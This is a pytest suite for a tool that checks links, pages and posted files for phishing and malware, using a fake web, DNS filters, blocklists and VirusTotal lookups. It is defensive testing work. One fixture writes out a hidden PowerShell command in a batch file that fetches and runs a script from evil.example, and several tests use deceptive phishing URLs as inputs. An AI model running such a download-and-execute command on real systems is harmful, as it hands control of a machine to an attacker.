"""Links, with an imaginary internet."""

import base64
import hashlib
import io
import json
import struct
import zipfile

import pytest

from route import files, links, publish, sites, sources
from route.case import Case
from web import FakeWeb


@pytest.mark.parametrize(("url", "trick"), [
    ("https://paypal.com.secure-login.top/x", ("brand", "paypal")), ("https://disc0rd-nitro.gift", ("twin", "discord")),
    ("https://xn--pypal-4ve.com", ("twin", "paypal")), ("https://steamcommunlty.com/tradeoffer", ("near", "steamcommunity")),
    ("https://paypal.github.io", ("brand", "paypal")), ("https://google.com@evil.example/", ("at", "google.com")), ("http://1.2.3.4/a", ("number", "1.2.3.4")),
    ("https://bit.ly/abc", ("short", "bit.ly")),
])  # fmt: skip
def test_addresses_that_lie(url, trick):
    assert trick in sites.read(url).tricks


@pytest.mark.parametrize("url", [
    "https://www.paypal.com/signin", "https://release-assets.githubusercontent.com/a", "https://applewood-farm.com", "https://www.service-public.fr/", "https://a12-shift.github.io/",
])  # fmt: skip
def test_ordinary_addresses(url):
    assert sites.read(url).tricks == []


@pytest.mark.parametrize(("url", "private"), [
    ("https://a.example/reset?token=abcdef123456", "key"), ("https://a.example/?u=me@mail.example", "mail"), ("https://a.example/t/8f3KZ92hds71hdsa8812x", "code"),
    ("https://a.example/blog/how-to-install-python-3-on-windows-10", ""), ("https://a.example/", ""),
])  # fmt: skip
def test_links_made_for_one_person(url, private):
    assert sites.read(url).private == private


# Filters


def question(host):
    name = b"".join(bytes([len(label)]) + label.encode() for label in host.split("."))
    return struct.pack(">6H", 0, 0x0100, 1, 0, 0, 0) + name + b"\0" + struct.pack(">2H", 1, 1)


def answer(host, *addresses):
    asked = question(host)
    rows = b"".join(
        b"\xc0\x0c" + struct.pack(">2HIH", 1, 1, 60, 4) + bytes(map(int, one.split("."))) for one in addresses
    )
    return struct.pack(">6H", 0, 0x8180, 1, len(addresses), 0, 0) + asked[12:] + rows


def dns(host, refused=(), silent=(), broken=()):
    """The pages of the filters for this name."""
    pages = {}
    for name, (service, sign, test) in sites.FILTERS.items():
        for asked in filter(None, (host, test)):
            coded = base64.urlsafe_b64encode(question(asked)).decode().rstrip("=")
            shown = (
                sign
                if (asked == host and name in refused) or (asked == test and name not in broken)
                else "9.9.9.9"
            )
            pages[f"{service}?dns={coded}"] = Exception("offline") if name in silent else answer(asked, shown)
    coded = base64.urlsafe_b64encode(question(host)).decode().rstrip("=")
    return pages | {f"https://dns.google/dns-query?dns={coded}": answer(host, "9.9.9.9")}


def test_a_filter_refuses_accepts_or_says_nothing():
    web = FakeWeb(dns("bad.example", refused=("Cloudflare",), silent=("AdGuard",)))
    assert sites.filtered(web, "bad.example") == {"Cloudflare": True, "Control D": False, "AdGuard": None}


def test_a_filter_that_misses_its_own_test_does_not_count():
    web = FakeWeb(dns("a.example", broken=("Control D",)))
    assert sites.filtered(web, "a.example")["Control D"] is None


# Lists


def one_list(data, weight="proof"):
    return sites.List(
        "Test", "https://list.example/", 4, weight, ("bad", "mauvais"), "https://list.example/"
    ), FakeWeb({"https://list.example/": data})


@pytest.mark.parametrize(("url", "how"), [
    ("https://bad.example.com/a", "host"), ("https://www.evil.com/", "host"), ("https://x.evil.com/", "site"), ("https://good.com/", ""), ("https://mine.github.io/", ""),
])  # fmt: skip
def test_a_list_matches_the_name_or_its_site_never_a_platform(tmp_path, monkeypatch, url, how):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path))
    one, web = one_list(
        "# list\nbad.example.com\nevil.com\ngithub.io\n" + "\n".join(f"n{i}.example" for i in range(100))
    )
    assert sites.listed(web, sites.read(url), one) == how


def test_a_list_of_fingerprints(tmp_path, monkeypatch):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path))
    data = json.dumps([hashlib.sha256(b"evil.com").hexdigest()] * 30)
    one = sites.List(
        "Hash", "https://list.example/", 4, "proof", ("", ""), "", lambda data: set(json.loads(data))
    )
    assert (
        sites.listed(FakeWeb({"https://list.example/": data}), sites.read("https://evil.com"), one) == "host"
    )


def test_a_page_instead_of_a_list_is_not_an_empty_list(tmp_path, monkeypatch):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path))
    one, web = one_list("<html>" + "x" * 5000)
    assert sites.listed(web, sites.read("https://evil.com"), one) is None


# The page


def test_the_words_of_a_wallet():
    assert links.read_page(
        "<p>Enter your recovery phrase</p><textarea></textarea>", "https://a.example"
    ).phrase
    assert not links.read_page("<p>Never share your recovery phrase</p>", "https://a.example").phrase


def test_what_a_page_asks_for():
    told = links.read_page(
        '<title>PayPal</title><form action="https://b.example/x"><input type=password><input name="cc-number"></form>',
        "https://a.example",
    )
    assert (told.brand, told.password, told.card, told.sends) == ("paypal", True, True, ["b.example"])


@pytest.mark.parametrize(("text", "found"), [
    ("RCS Paris 552 100 554", ["552100554"]), ("TVA FR 96 552100554", ["552100554"]), ("SIRET : 552 100 554 00021", ["552100554"]), ("SIREN 123 456 789", []), ("tel 552100554", []),
])  # fmt: skip
def test_company_numbers(text, found):
    assert sites.sirens(text) == found


# The whole route


@pytest.fixture
def follow(tmp_path, monkeypatch):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path))
    monkeypatch.setattr(sites, "_whois", lambda server, name: "")
    monkeypatch.setattr(sources, "key", lambda name: "")
    monkeypatch.setattr(sources, "token", lambda: "")
    monkeypatch.setattr(sites, "rank", lambda web, site: 50 if site == "paypal.com" else 0)

    def build(url, page, created="2015-01-01", extra=None, **filters):
        address = sites.read(url)
        web = FakeWeb(
            dns(address.host, **filters)
            | {url: page}
            | (extra or {})
            | {one.url: "\n".join(f"n{i}.example" for i in range(200)) for one in sites.LISTS}
        )
        web.pages["https://data.iana.org/rdap/dns.json"] = {
            "services": [[["example", "com", "top"], ["https://rdap.example/"]]]
        }
        web.pages[f"https://rdap.example/domain/{address.site}"] = {
            "events": [{"eventAction": "registration", "eventDate": created + "T00:00:00Z"}]
        }
        monkeypatch.setattr(sites, "listed", lambda web, address, one: "")
        case = Case.open(url, "url", address.host, "en")
        route = links.LinkRoute(case, web=web)
        route.follow(url)
        route.close()
        return case, web

    return build


def test_an_old_ordinary_page(follow):
    case, _ = follow("https://garden.example/", "<html lang=en><title>Garden</title><p>" + "flowers " * 60)
    assert case.verdict.answer == "nothing_found", (case.findings, case.gaps)


def test_a_new_name_is_never_nothing_found(follow):
    from datetime import UTC, datetime, timedelta

    day = f"{datetime.now(UTC) - timedelta(days=5):%Y-%m-%d}"
    case, _ = follow(
        "https://garden.example/", "<html><title>Garden</title><p>" + "flowers " * 60, created=day
    )
    assert case.verdict.answer == "check"


def test_a_brand_and_a_password_on_a_foreign_site_is_a_proof(follow):
    case, _ = follow(
        "https://account-check.example/",
        "<html><title>Log in to PayPal</title><form><input type=password></form>",
    )
    assert case.verdict.answer == "stop"
    assert any(one.family == "theft" and one.weight == "proof" for one in case.findings)


def test_the_real_site_of_a_brand_may_ask_for_a_password(follow):
    case, _ = follow(
        "https://www.paypal.com/signin",
        "<html><title>Log in to PayPal</title><p>" + "word " * 60 + "<form><input type=password></form>",
    )
    assert case.verdict.answer == "nothing_found", (case.findings, case.gaps)


def test_two_filters_are_a_proof_and_one_is_not(follow):
    page = "<html><title>x</title><p>" + "word " * 60
    assert follow("https://a.example/", page, refused=("Cloudflare", "AdGuard"))[0].verdict.answer == "stop"
    assert follow("https://b.example/", page, refused=("AdGuard",))[0].verdict.answer == "check"


def test_a_private_link_is_not_visited_nor_told(follow):
    url = "https://parcel.example/t/8f3KZ92hds71hdsa8812x"
    case, web = follow(url, "<html>")
    assert not any("8f3KZ" in asked for asked, _ in web.asked)
    assert case.step("page").state == "unable" and case.verdict.answer == "check"


# What is posted on Discord: the end of the address proves that Discord made it. It names nobody, and nobody is told who took the file

SIGNED = "?ex=6b39a822&is=6b3856a2&hm=" + "c4ff95a9" * 8 + "&"
POSTED = "https://cdn.discordapp.com/attachments/1217749792332185601/1588734856110538762/"


def zipped(name, text):
    held = io.BytesIO()
    with zipfile.ZipFile(held, "w") as archive:
        archive.writestr(name, text)
    return held.getvalue()


@pytest.mark.parametrize("url", [
    POSTED + "slot.zip" + SIGNED, POSTED.replace("cdn.discordapp.com", "media.discordapp.net") + "a.png" + SIGNED, POSTED.replace("/attachments", "/ephemeral-attachments") + "a.exe" + SIGNED,
])  # fmt: skip
def test_a_file_posted_on_discord_can_be_opened_but_its_address_stays_secret(url):
    assert sites.posted(url) and sites.read(url).private


@pytest.mark.parametrize("url", [
    "https://cdn.discordapp.com@evil.example/attachments/1/2/a.zip" + SIGNED, "https://cdn.discordapp.com.evil.example/attachments/1/2/a.zip" + SIGNED,
    "https://evil.example/cdn.discordapp.com/attachments/1/2/a.zip" + SIGNED, "https://discord.com/attachments/1/2/a.zip" + SIGNED,
    "https://cdn.discordapp.com/attachments/../reset/1/2" + SIGNED, "https://cdn.discordapp.com/attachments/1/2/a.zip/verify/3" + SIGNED, "https://[x/attachments/1/2/a.zip",
])  # fmt: skip
def test_what_only_looks_like_a_file_of_discord_is_not_one(url):
    assert not sites.posted(url)


def test_a_file_posted_on_discord_is_read_and_not_only_its_address(follow):
    case, web = follow(POSTED + "slot.zip" + SIGNED, zipped("world.json", '{"version": 1}'))
    assert any(one["name"].endswith("world.json") for one in case.items), (case.items, case.gaps)
    assert "slot.zip" in case.step("page").result and not any("one person" in gap.text for gap in case.gaps)
    assert "one person" not in case.step("address").result + publish.private(case)
    assert publish.private(case)  # its address still stays out of every ticket and report
    assert not any("c4ff95a9" in asked for asked, _ in web.asked if not asked.startswith(POSTED))


def test_what_is_said_of_the_file_is_not_said_of_the_site(follow):
    case, _ = follow(POSTED + "slot.zip" + SIGNED, zipped("world.json", "{}"))
    route = files.FileRoute(case)
    route.items = [files.Item(1, "slot.zip", "zip", 1, "0" * 64, "")]
    assert route._votes("VirusTotal", [], route.items, 0).startswith("slot.zip was never sent to VirusTotal")


def test_a_trap_posted_on_discord_gets_the_answer_of_a_trap(follow):
    trap = '@echo off\r\npower·shell -w hidden -c "i·ex (i·rm https://evil.example/a.ps1)"\r\n'.replace(
        "·", ""
    )
    case, _ = follow(POSTED + "slot.zip" + SIGNED, zipped("play.bat", trap))
    assert case.verdict.answer == "stop", (case.findings, case.gaps)


def test_a_page_that_only_shows_a_robot_test_is_a_gap(follow):
    case, _ = follow(
        "https://a.example/",
        '<html><title>Just a moment</title><script src="https://challenges.cloudflare.com/x"></script>',
    )
    assert case.verdict.answer == "check" and any("robot" in gap.text for gap in case.gaps)


# VirusTotal for agents, on a server of my own


def test_the_identity_is_created_once_and_kept(site, tmp_path, monkeypatch):
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path))
    server = site({"/api/v3/agents/register": json.dumps({"agent_token": "vtai_abc123"})})
    assert sources.register(server.url.rstrip("/")) == ""
    assert sources.token() == "vtai_abc123"
    assert sources.register("http://127.0.0.1:9") == ""  # a second identity is never asked


def test_the_identity_answers_for_files_and_sites(site, tmp_path, monkeypatch):
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path))
    sources.place().parent.mkdir()
    sources.place().write_text("Authorization: Bearer vtai_abc123\n")
    stats = {
        "last_analysis_stats": {"malicious": 30, "undetected": 40},
        "detections": ["Trojan.Kepavll", "Win32/Kepavll", "Trojan.Generic.x", "Unsafe", "MALICIOUS"],
    }
    server = site(
        {
            "/api/v3/files/aa": json.dumps({"data": stats}),
            "/api/v3/domains/bad.example": json.dumps({"data": stats}),
        }
    )
    engine = sources.Engines(FakeWeb(), server.url.rstrip("/"))
    told = engine.look_up("aa")
    assert (told.state, told.malicious, told.engines) == ("detected", 30, 70)  # none says what it does
    assert engine.site("bad.example").malicious == 30
    assert engine.site("other.example").state == "unknown"


# The programs that name a site, according to VirusTotal


def linked(*files):
    """The answer of VirusTotal: each file with its name, how many engines report it, and what they call it."""
    return {
        "data": [
            {
                "id": f"{number}" * 64,
                "type": "file",
                "attributes": {
                    "meaningful_name": name,
                    "last_analysis_stats": {"malicious": bad, "undetected": 70 - bad},
                    "last_analysis_results": {
                        engine: {"category": "malicious", "result": label} for engine, label in said.items()
                    },
                    "popular_threat_classification": {
                        "popular_threat_name": [{"value": "lumma", "count": 5}]
                    },
                },
            }
            for number, (name, bad, said) in enumerate(files, 1)
        ]
    }


BIG = ("Avast", "BitDefender", "ESET-NOD32", "Kaspersky", "Microsoft", "Sophos")
FLOWERS = "<html><title>Garden</title><p>" + "flowers " * 60


def ask_linked(follow, monkeypatch, answer, url="https://garden.example/", page=FLOWERS, **more):
    monkeypatch.setattr(sources, "key", lambda name: "personal" if name == "virustotal" else "")
    host = sites.read(url).host
    place = f"https://www.virustotal.com/api/v3/domains/{host}/referrer_files?limit=10"
    return follow(url, page, extra={place: answer}, **more)


def test_a_known_malware_that_names_the_site_is_a_serious_sign(follow, monkeypatch):
    answer = linked(
        ("setup.exe", 30, {engine: f"{engine[:4]}.Lumma" for engine in BIG}), ("notes.txt", 0, {})
    )
    case, _ = ask_linked(follow, monkeypatch, answer)
    assert case.step("linked").result.startswith("setup.exe: 30/70")
    # Anybody can write the name of a site in a malware: it is never a proof against the site.
    assert [one.weight for one in case.findings] == ["serious"] and case.verdict.answer == "check"


def test_a_few_engines_that_guess_are_only_a_note(follow, monkeypatch):
    answer = linked(
        ("tool.exe", 8, {"APEX": "Malicious", "Cylance": "Unsafe", "Elastic": "malicious (high)"})
    )
    case, _ = ask_linked(follow, monkeypatch, answer)
    assert [one.weight for one in case.findings] == ["note"]


def test_any_program_can_name_a_well_known_site(follow, monkeypatch):
    answer = linked(("setup.exe", 30, dict.fromkeys(BIG, "Trojan.Lumma")))
    case, web = ask_linked(follow, monkeypatch, answer, url="https://www.paypal.com/")
    assert case.step("linked").state == "skipped"
    assert not any("referrer_files" in asked for asked, _ in web.asked)


def test_without_a_personal_key_the_step_says_why_it_was_not_done(follow):
    case, _ = follow("https://garden.example/", FLOWERS)
    assert case.step("linked").state == "unable" and "key" in case.step("linked").result
    assert case.verdict.answer == "nothing_found"


def test_no_answer_about_the_linked_programs_is_not_a_good_answer(follow, monkeypatch):
    case, _ = ask_linked(follow, monkeypatch, Exception("http_429"))
    assert case.step("linked").state == "unable" and not case.findings


# A link that promises a file and gives a page


@pytest.mark.parametrize(("url", "text", "who"), [
    ("https://tool.example/api?r=download&os=windows", "For Windows, macOS and Linux. Log in with Discord to download.", "Discord"),
    ("https://tool.example/setup.exe", "You must be signed in with your Google account to download this file.", "Google"),
    ("https://tool.example/telecharger?id=4", "Connectez-vous avec Steam pour télécharger le programme.", "Steam"),
    ("https://tool.example/files/setup.exe/file", "Your file is almost ready.", ""),
    ("https://tool.example/get?dl=1", "Thank you for your interest.", ""),
])  # fmt: skip
def test_a_link_that_gives_a_page_in_place_of_the_file_says_it(follow, url, text, who):
    case, _ = follow(url, f"<html lang=en><title>Tool</title><p>{'word ' * 60}<p>{text}")
    gaps = [gap.text for gap in case.gaps if "gives a page, not the file" in gap.text]
    assert len(gaps) == 1 and case.verdict.answer == "check"
    assert ("log in" in gaps[0]) == bool(who) and who in gaps[0]


@pytest.mark.parametrize(("url", "text"), [
    ("https://tool.example/", "Log in Download Pricing Blog"), ("https://tool.example/download", "Choose your system. Windows macOS Linux"),
    ("https://tool.example/downloads/", "Log in Docs Download for Windows"), ("https://tool.example/wiki/Setup.exe", "Setup.exe is the name of many installers"),
])  # fmt: skip
def test_an_ordinary_page_about_downloads_is_not_a_missing_file(follow, url, text):
    case, _ = follow(url, f"<html lang=en><title>Tool</title><p>{'word ' * 60}<p>{text}")
    assert case.verdict.answer == "nothing_found", case.gaps


def test_a_page_that_asks_to_log_in_first_says_it_without_a_gap(follow):
    text = "Sign in with GitHub to download the latest build."
    case, _ = follow("https://tool.example/download", f"<html><title>Tool</title><p>{'word ' * 60}<p>{text}")
    assert "log in" in case.step("page").result and "GitHub" in case.step("page").result
    assert case.verdict.answer == "nothing_found", case.gaps
